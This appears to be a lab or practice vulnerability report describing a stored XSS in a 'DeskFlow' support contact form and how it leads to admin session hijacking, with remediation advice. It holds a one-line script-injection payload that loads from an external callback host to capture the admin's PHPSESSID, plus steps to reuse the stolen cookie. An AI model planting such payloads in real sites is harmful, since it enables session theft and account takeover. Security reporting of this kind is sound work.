## Title
Stored XSS in DeskFlow Contact Form Leads to Admin Session Hijacking and Account Takeover

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the Contact Support form at `https://deskflow.pwnedbox.site/`. User input submitted to the `Name, Subject, and Desc` fields is stored and rendered in the admin panel without context-aware output encoding. An unauthenticated attacker can submit an external script payload that fires when an administrator views the enquiry, capturing the admin's `PHPSESSID` and allowing full admin account takeover.

## Vulnerable Endpoint
`https://deskflow.pwnedbox.site/`

## Payload Used
```
  '"><script src=https://xss.report/c/cybrnoob></script>
```
## POC / Steps to Reproduce
1. Interact with the interface at `https://deskflow.pwnedbox.site/` and submit the payloads at the `Contact Support` form as seen below.
    <img width="1920" height="1080" alt="SCR-20261130-qznc" src="https://github.com/user-attachments/assets/b7c92aeb-5243-4215-b5ee-6fefe7ed67b1" />

2. Login to the admin panel to view the submitted enquiry and see if the payload is reflected in the source code.
  - Here it can be seen that it reflects in three input boxes - `Name`, `Subject` and `Desc`.
    <img width="960" height="540" alt="SCR-20261130-qzss" src="https://github.com/user-attachments/assets/97f1f2ed-e0ca-407e-a697-7655053ceac4" />
    <img width="960" height="540" alt="SCR-20261130-qztf" src="https://github.com/user-attachments/assets/96e3de10-f335-43ee-ab3b-db02cf1b783c" />
    <img width="960" height="540" alt="SCR-20261130-qzuw" src="https://github.com/user-attachments/assets/582b6ec7-dee1-47e0-abd8-c8cc2f41f747" />

3. The payload includes a callback to the attacker controlled domain wherein the captured session content will be displayed.
    <img width="960" height="540" alt="SCR-20261130-qzyg" src="https://github.com/user-attachments/assets/7380262f-f573-4ff6-abae-8ca9549d6734" />

4. Using the `PHPSESSID` captured at the attacker controlled domain, try to login to the admin panel.
  - Here we open an incognito window and successfully login to the admin account using the captured cookie.
    <img width="960" height="540" alt="SCR-20261130-rafn" src="https://github.com/user-attachments/assets/a4372206-b161-44bd-b698-129a24ed3495" />
    <img width="960" height="540" alt="SCR-20261130-raiw" src="https://github.com/user-attachments/assets/50a405d4-a93a-4521-ad97-d5d06d473b72" />

5. With the captured admin session, the attacker has full administrative access to the application, including viewing, modifying, or exfiltrating all stored content and any other data available to the admin role.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Set the PHPSESSID cookie with HttpOnly, Secure, and SameSite=Strict/Lax so it cannot be read via JavaScript.
6. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
